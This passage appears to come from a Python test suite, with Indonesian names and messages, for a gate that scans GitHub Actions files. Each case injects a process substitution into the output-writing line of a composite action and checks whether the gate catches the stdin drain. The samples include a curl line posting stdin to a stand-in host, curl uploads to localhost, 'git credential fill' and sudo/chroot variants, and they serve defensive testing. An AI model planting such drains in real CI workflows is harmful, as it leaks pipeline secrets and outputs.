                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru143 = isi_aksi143.replace(
            baris_aksi143,
            baris_aksi143.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(unshare -Ur cat; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru143 != isi_aksi143, \
        "suntikan aksi143 tidak menembak"
    with open(berkas_aksi143, "w", encoding="utf-8") as f:
        f.write(isi_baru143)
    rc, out = jalan(subunshare,
                    [sys.executable, GERBANG, "--semua"])
    periksa("pembungkus unshare transparan: pembaca di baliknya penguras — gerbang gagal (Audit 1065)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subunshare, ignore_errors=True)

    subsocat = klon(tmp, "subsocat")
    berkas_aksi144 = os.path.join(
        subsocat, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi144, encoding="utf-8") as f:
        isi_aksi144 = f.read()
    baris_aksi144 = [b for b in isi_aksi144.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru144 = isi_aksi144.replace(
            baris_aksi144,
            baris_aksi144.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(socat - /dev/null; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru144 != isi_aksi144, \
        "suntikan aksi144 tidak menembak"
    with open(berkas_aksi144, "w", encoding="utf-8") as f:
        f.write(isi_baru144)
    rc, out = jalan(subsocat,
                    [sys.executable, GERBANG, "--semua"])
    periksa("alamat STDIO socat membaca stdin: penguras — gerbang gagal (Audit 1066)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subsocat, ignore_errors=True)

    submawk = klon(tmp, "submawk")
    berkas_aksi145 = os.path.join(
        submawk, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi145, encoding="utf-8") as f:
        isi_aksi145 = f.read()
    baris_aksi145 = [b for b in isi_aksi145.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru145 = isi_aksi145.replace(
            baris_aksi145,
            baris_aksi145.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(mawk '{print}'; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru145 != isi_aksi145, \
        "suntikan aksi145 tidak menembak"
    with open(berkas_aksi145, "w", encoding="utf-8") as f:
        f.write(isi_baru145)
    rc, out = jalan(submawk,
                    [sys.executable, GERBANG, "--semua"])
    periksa("varian nama awk dinilai keluarga skrip: penguras — gerbang gagal (Audit 1067)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(submawk, ignore_errors=True)

    subcurl = klon(tmp, "subcurl")
    berkas_aksi146 = os.path.join(
        subcurl, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi146, encoding="utf-8") as f:
        isi_aksi146 = f.read()
    baris_aksi146 = [b for b in isi_aksi146.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru146 = isi_aksi146.replace(
            baris_aksi146,
            baris_aksi146.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(curl -d @- https://contoh.invalid/; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru146 != isi_aksi146, \
        "suntikan aksi146 tidak menembak"
    with open(berkas_aksi146, "w", encoding="utf-8") as f:
        f.write(isi_baru146)
    rc, out = jalan(subcurl,
                    [sys.executable, GERBANG, "--semua"])
    periksa("curl -d @- membaca data dari stdin: penguras — gerbang gagal (Audit 1068)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subcurl, ignore_errors=True)

    subgpg = klon(tmp, "subgpg")
    berkas_aksi147 = os.path.join(
        subgpg, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi147, encoding="utf-8") as f:
        isi_aksi147 = f.read()
    baris_aksi147 = [b for b in isi_aksi147.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru147 = isi_aksi147.replace(
            baris_aksi147,
            baris_aksi147.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(gpg --batch --pinentry-mode loopback --passphrase x -c; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru147 != isi_aksi147, \
        "suntikan aksi147 tidak menembak"
    with open(berkas_aksi147, "w", encoding="utf-8") as f:
        f.write(isi_baru147)
    rc, out = jalan(subgpg,
                    [sys.executable, GERBANG, "--semua"])
    periksa("gpg batch simetris membaca plaintext dari stdin: penguras — gerbang gagal (Audit 1069)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subgpg, ignore_errors=True)

    subsyscat = klon(tmp, "subsyscat")
    berkas_aksi148 = os.path.join(
        subsyscat, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi148, encoding="utf-8") as f:
        isi_aksi148 = f.read()
    baris_aksi148 = [b for b in isi_aksi148.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru148 = isi_aksi148.replace(
            baris_aksi148,
            baris_aksi148.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(systemd-cat; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru148 != isi_aksi148, \
        "suntikan aksi148 tidak menembak"
    with open(berkas_aksi148, "w", encoding="utf-8") as f:
        f.write(isi_baru148)
    rc, out = jalan(subsyscat,
                    [sys.executable, GERBANG, "--semua"])
    periksa("systemd-cat tanpa perintah meneruskan stdin: penguras — gerbang gagal (Audit 1070)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subsyscat, ignore_errors=True)

    submake = klon(tmp, "submake")
    berkas_aksi149 = os.path.join(
        submake, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi149, encoding="utf-8") as f:
        isi_aksi149 = f.read()
    baris_aksi149 = [b for b in isi_aksi149.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru149 = isi_aksi149.replace(
            baris_aksi149,
            baris_aksi149.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(make -f -; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru149 != isi_aksi149, \
        "suntikan aksi149 tidak menembak"
    with open(berkas_aksi149, "w", encoding="utf-8") as f:
        f.write(isi_baru149)
    rc, out = jalan(submake,
                    [sys.executable, GERBANG, "--semua"])
    periksa("make -f - membaca makefile dari stdin: penguras — gerbang gagal (Audit 1071)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(submake, ignore_errors=True)

    submore = klon(tmp, "submore")
    berkas_aksi150 = os.path.join(
        submore, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi150, encoding="utf-8") as f:
        isi_aksi150 = f.read()
    baris_aksi150 = [b for b in isi_aksi150.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru150 = isi_aksi150.replace(
            baris_aksi150,
            baris_aksi150.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(more; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru150 != isi_aksi150, \
        "suntikan aksi150 tidak menembak"
    with open(berkas_aksi150, "w", encoding="utf-8") as f:
        f.write(isi_baru150)
    rc, out = jalan(submore,
                    [sys.executable, GERBANG, "--semua"])
    periksa("pager pada stdin pipa menguras: gerbang gagal (Audit 1072)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(submore, ignore_errors=True)

    skenario_substitusi(tmp, 'sub151',
                        '> >(comm -1 - berkas; cat >> "$GITHUB_OUTPUT")',
                        'comm -1 bendera: gerbang gagal (Audit 1074)', False)

    skenario_substitusi(tmp, 'sub152',
                        '> >(openssl dgst -sha256 -; cat >> "$GITHUB_OUTPUT")',
                        "openssl dgst operand '-': gerbang gagal (Audit 1075)", False)

    skenario_substitusi(tmp, 'sub153',
                        '> >(openssl sha256 -; cat >> "$GITHUB_OUTPUT")',
                        "openssl alias digest '-': gerbang gagal (Audit 1075)", False)

    skenario_substitusi(tmp, 'sub154',
                        '> >(openssl enc -base64 -in -; cat >> "$GITHUB_OUTPUT")',
                        "openssl enc -in '-': gerbang gagal (Audit 1075)", False)

    skenario_substitusi(tmp, 'sub155',
                        '> >(openssl dgst -rand berkas -sha256; cat >> "$GITHUB_OUTPUT")',
                        'openssl -rand bernilai: gerbang gagal (Audit 1076)', False)

    skenario_substitusi(tmp, 'sub156',
                        '> >(tar tf -; cat >> "$GITHUB_OUTPUT")',
                        'tar bundel gaya lama: gerbang gagal (Audit 1077)', False)

    skenario_substitusi(tmp, 'sub157',
                        '> >(tar -tf-; cat >> "$GITHUB_OUTPUT")',
                        'tar nilai -f merekat: gerbang gagal (Audit 1077)', False)

    skenario_substitusi(tmp, 'sub158',
                        '> >(tar -cf - berkas; cat >> "$GITHUB_OUTPUT")',
                        "tar mode buat '-f -' keluaran: gerbang lolos (Audit 1078)", True)

    skenario_substitusi(tmp, 'sub159',
                        '> >(git hash-object --stdin-paths; cat >> "$GITHUB_OUTPUT")',
                        'git hash-object --stdin-paths: gerbang gagal (Audit 1079)', False)

    skenario_substitusi(tmp, 'sub160',
                        '> >(git credential fill; cat >> "$GITHUB_OUTPUT")',
                        'git credential fill: gerbang gagal (Audit 1079)', False)

    skenario_substitusi(tmp, 'sub161',
                        '> >(git mktree; cat >> "$GITHUB_OUTPUT")',
                        'git mktree: gerbang gagal (Audit 1079)', False)

    skenario_substitusi(tmp, 'sub162',
                        '> >(git commit -F -; cat >> "$GITHUB_OUTPUT")',
                        "git commit -F '-': gerbang gagal (Audit 1079)", False)

    skenario_substitusi(tmp, 'sub163',
                        '> >(pr +3; cat >> "$GITHUB_OUTPUT")',
                        'operand +N pr: gerbang gagal (Audit 1080)', False)

    skenario_substitusi(tmp, 'sub164',
                        '> >(tail +2; cat >> "$GITHUB_OUTPUT")',
                        'operand +N tail: gerbang gagal (Audit 1080)', False)

    skenario_substitusi(tmp, 'sub165',
                        '> >(sort +2; cat >> "$GITHUB_OUTPUT")',
                        'operand +N sort: gerbang gagal (Audit 1080)', False)

    skenario_substitusi(tmp, 'sub166',
                        '> >(python3 -i -c pass; cat >> "$GITHUB_OUTPUT")',
                        'python -i sesudah -c: gerbang gagal (Audit 1081)', False)

    skenario_substitusi(tmp, 'sub167',
                        '> >(bash -ec cat; cat >> "$GITHUB_OUTPUT")',
                        'bundel shell -ec: gerbang gagal (Audit 1082)', False)

    skenario_substitusi(tmp, 'sub168',
                        '> >(python3 -ic pass; cat >> "$GITHUB_OUTPUT")',
                        'bundel python -ic: gerbang gagal (Audit 1082)', False)

    skenario_substitusi(tmp, 'sub169',
                        '> >(sudo -ns; cat >> "$GITHUB_OUTPUT")',
                        'bundel sudo -ns: gerbang gagal (Audit 1082)', False)

    skenario_substitusi(tmp, 'sub170',
                        '> >(bash -s berkas; cat >> "$GITHUB_OUTPUT")',
                        'shell -s operand $0: gerbang gagal (Audit 1083)', False)

    skenario_substitusi(tmp, 'sub171',
                        '> >(chroot --userspec root / cat; cat >> "$GITHUB_OUTPUT")',
                        'chroot tabel opsi: gerbang gagal (Audit 1084)', False)

    skenario_substitusi(tmp, 'sub172',
                        '> >(curl -d@- http://127.0.0.1:9/x; cat >> "$GITHUB_OUTPUT")',
                        'curl -d@- merekat: gerbang gagal (Audit 1085)', False)

    skenario_substitusi(tmp, 'sub173',
                        '> >(curl -F a=@- http://127.0.0.1:9/x; cat >> "$GITHUB_OUTPUT")',
                        'curl -F a=@-: gerbang gagal (Audit 1085)', False)

    skenario_substitusi(tmp, 'sub174',
                        '> >(curl --form a=@- http://127.0.0.1:9/x; cat >> "$GITHUB_OUTPUT")',
                        'curl --form a=@-: gerbang gagal (Audit 1085)', False)

    skenario_substitusi(tmp, 'sub175',
                        '> >(curl --data-urlencode name@- http://127.0.0.1:9/x; cat >> "$GITHUB_OUTPUT")',
                        'curl urlencode name@-: gerbang gagal (Audit 1085)', False)

    skenario_substitusi(tmp, 'sub176',
                        '> >(curl --data-raw - http://127.0.0.1:9/x; cat >> "$GITHUB_OUTPUT")',
                        "curl --data-raw '-' harfiah: gerbang lolos (Audit 1086)", True)

    skenario_substitusi(tmp, 'sub177',
                        '> >(tr -d a b; cat >> "$GITHUB_OUTPUT")',
                        'tr -d dua himpunan galat: gerbang lolos (Audit 1087)', True)

    skenario_substitusi(tmp, 'sub178',
                        '> >(tar -tf - < berkas; cat >> "$GITHUB_OUTPUT")',
                        'khusus buta redirect ekor tar: gerbang lolos (Audit 1088)', True)

    skenario_substitusi(tmp, 'sub179',
                        '> >(git hash-object --stdin < berkas; cat >> "$GITHUB_OUTPUT")',
                        'khusus buta redirect ekor git: gerbang lolos (Audit 1088)', True)

    skenario_substitusi(tmp, 'sub180',
                        '> >(socat - /dev/null < berkas; cat >> "$GITHUB_OUTPUT")',
                        'khusus buta redirect ekor socat: gerbang lolos (Audit 1088)', True)

    skenario_substitusi(tmp, 'sub181',
                        '> >(more berkas; cat >> "$GITHUB_OUTPUT")',
                        'more beroperand tetap menguras: gerbang gagal (Audit 1089)', False)

    skenario_substitusi(tmp, 'sub182',
                        '> >(python3 -m json.tool berkas; cat >> "$GITHUB_OUTPUT")',
                        'python -m operand berkas: gerbang lolos (Audit 1090)', True)

    skenario_substitusi(tmp, 'sub183',
                        '> >(python3 -m asyncio; cat >> "$GITHUB_OUTPUT")',
                        'python -m asyncio REPL: gerbang gagal (Audit 1091)', False)

    skenario_substitusi(tmp, 'sub184',
                        '> >(nc -z 127.0.0.1 9; cat >> "$GITHUB_OUTPUT")',
                        'nc -z pindai: gerbang lolos (Audit 1092)', True)

    skenario_substitusi(tmp, 'sub185',
                        '> >(patch -i berkas2 berkas; cat >> "$GITHUB_OUTPUT")',
                        'patch -i sumber berkas: gerbang lolos (Audit 1093)', True)

    skenario_substitusi(tmp, 'sub3302',
                        '> >(patch -p abc -; cat >> "$GITHUB_OUTPUT")',
                        'patch -p abc: strip count bukan angka, galat: gerbang lolos (Audit 3289)', True)

    skenario_substitusi(tmp, 'sub3302b',
                        '> >(patch -F xyz -; cat >> "$GITHUB_OUTPUT")',
                        'patch -F xyz: fuzz factor bukan angka, galat: gerbang lolos (Audit 3289)', True)

    skenario_substitusi(tmp, 'sub3302c',
                        '> >(patch --strip=abc -; cat >> "$GITHUB_OUTPUT")',
                        'patch --strip=abc: strip count bukan angka, galat: gerbang lolos (Audit 3289)', True)

    skenario_substitusi(tmp, 'sub3302d',
                        '> >(patch -p -1 -; cat >> "$GITHUB_OUTPUT")',
                        'patch -p -1: strip count negatif, galat: gerbang lolos (Audit 3289)', True)

    skenario_substitusi(tmp, 'sub3302e',
                        '> >(patch -p 1 -; cat >> "$GITHUB_OUTPUT")',
                        'patch -p 1 -: kontrol, nilai sah tetap menguras (Audit 3289)', False)

    skenario_substitusi(tmp, 'sub3403',
                        '> >(patch --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'patch --bogus: opsi panjang tak dikenal, galat: gerbang lolos (Audit 3403)', True)

    skenario_substitusi(tmp, 'sub3403b',
                        '> >(patch -Z9 -; cat >> "$GITHUB_OUTPUT")',
                        'patch -Z9: huruf pendek tak dikenal sesudah bendera, galat: gerbang lolos (Audit 3403)', True)

    skenario_substitusi(tmp, 'sub3403c',
                        '> >(patch -Q -; cat >> "$GITHUB_OUTPUT")',
                        'patch -Q: huruf pendek tak dikenal, galat: gerbang lolos (Audit 3403)', True)

    skenario_substitusi(tmp, 'sub3403d',
                        '> >(patch --bogus-option -; cat >> "$GITHUB_OUTPUT")',
                        'patch --bogus-option: opsi panjang tak dikenal, galat: gerbang lolos (Audit 3403)', True)

    skenario_substitusi(tmp, 'sub3403e',
                        '> >(patch -9 -; cat >> "$GITHUB_OUTPUT")',
                        'patch -9: angka sebagai huruf opsi, galat: gerbang lolos (Audit 3403)', True)

    skenario_substitusi(tmp, 'sub3403f',
                        '> >(patch --debug=abc -; cat >> "$GITHUB_OUTPUT")',
                        'patch --debug=abc: level debug bukan angka, galat: gerbang lolos (Audit 3407)', True)

    skenario_substitusi(tmp, 'sub3403g',
                        '> >(patch -x 5 -; cat >> "$GITHUB_OUTPUT")',
                        'patch -x 5 -: nilai -x dimakan, patch dari stdin tetap menguras (Audit 3407)', False)

    skenario_substitusi(tmp, 'sub3403h',
                        '> >(patch -x5 -; cat >> "$GITHUB_OUTPUT")',
                        'patch -x5 -: nilai -x merekat, patch dari stdin tetap menguras (Audit 3407)', False)

    skenario_substitusi(tmp, 'sub3403i',
                        '> >(patch --debug 5 -; cat >> "$GITHUB_OUTPUT")',
                        'patch --debug 5 -: nilai --debug dimakan, patch dari stdin tetap menguras (Audit 3407)', False)

    skenario_substitusi(tmp, 'sub3403j',
                        '> >(patch -x abc -; cat >> "$GITHUB_OUTPUT")',
                        'patch -x abc: level debug bukan angka, galat: gerbang lolos (Audit 3407)', True)

    skenario_substitusi(tmp, 'sub3403k',
                        '> >(patch --debug abc -; cat >> "$GITHUB_OUTPUT")',
                        'patch --debug abc: level debug bukan angka, galat: gerbang lolos (Audit 3407)', True)

    skenario_substitusi(tmp, 'sub3403l',
                        '> >(patch -x -; cat >> "$GITHUB_OUTPUT")',
                        'patch -x -: nilai -x adalah tanda minus, bukan angka, galat: gerbang lolos (Audit 3407)', True)

    skenario_substitusi(tmp, 'sub3403m',
                        '> >(patch -x; cat >> "$GITHUB_OUTPUT")',
                        'patch -x: opsi angka tanpa nilai, galat: gerbang lolos (Audit 3407)', True)

    skenario_substitusi(tmp, 'sub3403n',
                        '> >(patch -p; cat >> "$GITHUB_OUTPUT")',
                        'patch -p: opsi angka tanpa nilai, galat: gerbang lolos (Audit 3407)', True)

    skenario_substitusi(tmp, 'sub341601',
                        '> >(nl --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'nl --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341602',
                        '> >(chpasswd --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'chpasswd --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341603',
                        '> >(newusers --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'newusers --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341604',
                        '> >(chgpasswd --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'chgpasswd --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341605',
                        '> >(pl2pm --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pl2pm --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341606',
                        '> >(utmpdump --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'utmpdump --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341607',
                        '> >(pr --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pr --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341608',
                        '> >(ptx --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'ptx --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341609',
                        '> >(numfmt --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'numfmt --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341610',
                        '> >(expand --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'expand --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341611',
                        '> >(unexpand --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'unexpand --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341612',
                        '> >(tsort --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'tsort --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341613',
                        '> >(sum --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'sum --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341614',
                        '> >(wall --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'wall --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341615',
                        '> >(logger --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'logger --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341616',
                        '> >(bunzip2 --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'bunzip2 --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341617',
                        '> >(bzcat --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'bzcat --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341618',
                        '> >(bzip2 --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'bzip2 --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341619',
                        '> >(c++filt --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'c++filt --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341620',
                        '> >(chardetect --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'chardetect --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341621',
                        '> >(debconf-set-selections --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'debconf-set-selections --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341622',
                        '> >(dirmngr --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'dirmngr --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341623',
                        '> >(funzip --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'funzip --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341624',
                        '> >(gpg-connect-agent --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'gpg-connect-agent --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341625',
                        '> >(json_pp --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'json_pp --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341626',
                        '> >(lzcat --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'lzcat --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341627',
                        '> >(lzma --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'lzma --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341628',
                        '> >(md5sum.textutils --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'md5sum.textutils --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341629',
                        '> >(piconv --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'piconv --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341630',
                        '> >(pod2html --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pod2html --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341631',
                        '> >(pod2man --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pod2man --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341632',
                        '> >(pod2text --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pod2text --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341633',
                        '> >(pod2usage --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pod2usage --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341634',
                        '> >(podchecker --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'podchecker --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341635',
                        '> >(shasum --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'shasum --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341636',
                        '> >(splain --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'splain --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341637',
                        '> >(streamzip --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'streamzip --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341638',
                        '> >(uconv --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'uconv --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341639',
                        '> >(uncompress --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'uncompress --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341640',
                        '> >(unlzma --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'unlzma --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341641',
                        '> >(unxz --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'unxz --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341642',
                        '> >(unzstd --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'unzstd --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341643',
                        '> >(xz --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'xz --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341644',
                        '> >(xzcat --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'xzcat --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341645',
                        '> >(zstd --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'zstd --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341646',
                        '> >(zstdcat --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'zstdcat --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341647',
                        '> >(zstdmt --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'zstdmt --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341648',
                        '> >(ebtables-restore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'ebtables-restore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341649',
                        '> >(ip6tables-legacy-restore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'ip6tables-legacy-restore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341650',
                        '> >(ip6tables-nft-restore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'ip6tables-nft-restore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341651',
                        '> >(ip6tables-restore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'ip6tables-restore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341652',
                        '> >(iptables-legacy-restore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'iptables-legacy-restore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341653',
